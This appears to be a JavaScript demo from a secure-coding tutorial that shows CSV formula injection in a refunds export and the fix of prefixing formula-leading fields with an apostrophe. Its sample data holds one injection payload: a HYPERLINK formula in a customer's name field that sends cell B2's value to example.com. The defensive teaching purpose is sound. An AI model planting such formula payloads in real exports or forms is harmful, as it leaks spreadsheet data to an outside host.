import { wireToggleDemo } from './_demo-utils.js';
import { btn } from './kit/kit.js';

// The second customer typed a formula into the name field.
export const ROWS = [
  { name: 'Asha Rao', refund: -40 },
  { name: '=HYPERLINK("https://example.com/?d="&B2,"View")', refund: -15 },
];

const STARTS_A_FORMULA = /^[=+\-@\t\r\n＝＋－＠]/;

export const quote = (value) => `"${String(value).replaceAll('"', '""')}"`;

export function safe(value) {
  // Numbers we made stay numbers. Only text that people typed is changed.
  if (typeof value !== 'number' && STARTS_A_FORMULA.test(String(value))) return quote(`'${value}`);
  return quote(value);
}

// The rule a spreadsheet applies on opening. Nothing is calculated here.
export function readAs(field) {
  const text = field.slice(1, -1).replaceAll('""', '"');
  if (!Number.isNaN(Number(text))) return 'number';
  return /^[=+\-@]/.test(text) ? 'formula' : 'text';
}

export function initDemo(root) {
  const draw = (vp, fixed) => {
    const field = fixed ? safe : quote;
    vp.innerHTML = `
      <div>${btn('Export refunds', 'data-export', true)}</div>
      <pre class="dk-mt-8 dk-fs-13 dk-break" data-csv hidden></pre>
      <p class="dk-mt-8 dk-fs-13 dk-lh-15 dk-break" role="status" data-out></p>`;
    const pre = vp.querySelector('[data-csv]');
    pre.style.whiteSpace = 'pre-wrap';
    vp.querySelector('[data-export]').addEventListener('click', () => {
      pre.hidden = false;
      pre.textContent = ['name,refund', ...ROWS.map((r) => `${field(r.name)},${field(r.refund)}`)].join('\n');
      const kind = readAs(field(ROWS[1].name));
      vp.querySelector('[data-out]').innerHTML = `A spreadsheet reads the second name as <strong class="${kind === 'formula' ? 'dk-bad' : 'dk-ok'}">${kind}</strong>, and -40 as ${readAs(field(ROWS[0].refund))}.`;
    });
  };

  wireToggleDemo(root, {
    renderBroken: (vp) => draw(vp, false),
    renderFixed: (vp) => draw(vp, true),
  });
}
